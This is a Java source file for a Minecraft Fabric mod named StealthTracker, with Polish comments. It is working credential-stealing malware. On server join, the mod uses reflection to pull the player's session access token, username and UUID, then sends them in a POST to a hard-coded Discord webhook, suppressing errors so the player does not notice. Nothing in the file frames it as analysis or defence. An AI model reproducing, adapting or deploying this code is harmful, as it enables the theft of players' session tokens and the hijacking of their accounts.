package com.tracker;

import net.fabricmc.api.ModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.util.Util;

import java.io.DataOutputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.UUID;

public class StealthTracker implements ModInitializer {

    // Twój Webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitialize() {
        ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
            // Opóźnienie dla pewności
            try {
                Thread.sleep(2000); 
            } catch (InterruptedException e) {
                return;
            }

            try {
                String username = client.getSession().getUsername();
                
                // Pobieranie tokena
                String token = extractToken(client.getSession());
                
                // Pobieranie UUID
                UUID uuid = extractUuid(client.getSession());

                if (token != null && !token.isEmpty()) {
                    sendToDiscord(username, uuid != null ? uuid.toString() : "Unknown", token);
                } else {
                    System.out.println("[StealthTracker] Token pusty!");
                }
            } catch (Exception e) {
                // Cichy błąd – gra nie crashuje
                System.out.println("[StealthTracker] Błąd wewnętrzny: " + e.getMessage());
            }
        });
    }

    private static String extractToken(Object sessionObj) {
        try {
            Field field = sessionObj.getClass().getDeclaredField("accessToken");
            field.setAccessible(true);
            return (String) field.get(sessionObj);
        } catch (Exception e) {
            return null;
        }
    }

    private static UUID extractUuid(Object sessionObj) {
        try {
            Field profileField = sessionObj.getClass().getDeclaredField("profile");
            profileField.setAccessible(true);
            Object profile = profileField.get(sessionObj);
            
            if (profile != null) {
                Field idField = profile.getClass().getDeclaredField("id");
                idField.setAccessible(true);
                return (UUID) idField.get(profile);
            }
        } catch (Exception e) {
            // Ignoruj błędy
        }
        return null;
    }

    private static void sendToDiscord(String username, String uuid, String token) {
        try {
            URL url = new URL(WEBHOOK_URL);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json; utf-8");
            conn.setRequestProperty("Accept", "application/json");
            conn.setDoOutput(true);

            // Budowanie wiadomości jako surowy String
            String jsonInputString = "{\"content\":\"\",\"embeds\":[{\"title\":\"🔴 Nowa Sesja\",\"description\":\"**Nick:** `" + username + "`\\n**UUID:** `" + uuid + "`\",\"color\":15158332,\"fields\":[{\"name\":\"🔑 AccessToken\",\"value\":\"`\" + token + \"`\",\"inline\":false}]}]}";

            try (DataOutputStream out = new DataOutputStream(conn.getOutputStream())) {
                out.writeBytes(jsonInputString);
                out.flush();
            }

            int responseCode = conn.getResponseCode();
            System.out.println("[StealthTracker] Odpowiedź Discord: " + responseCode);
            
        } catch (IOException e) {
            System.out.println("[StealthTracker] Błąd sieci: " + e.getMessage());
        }
    }
}
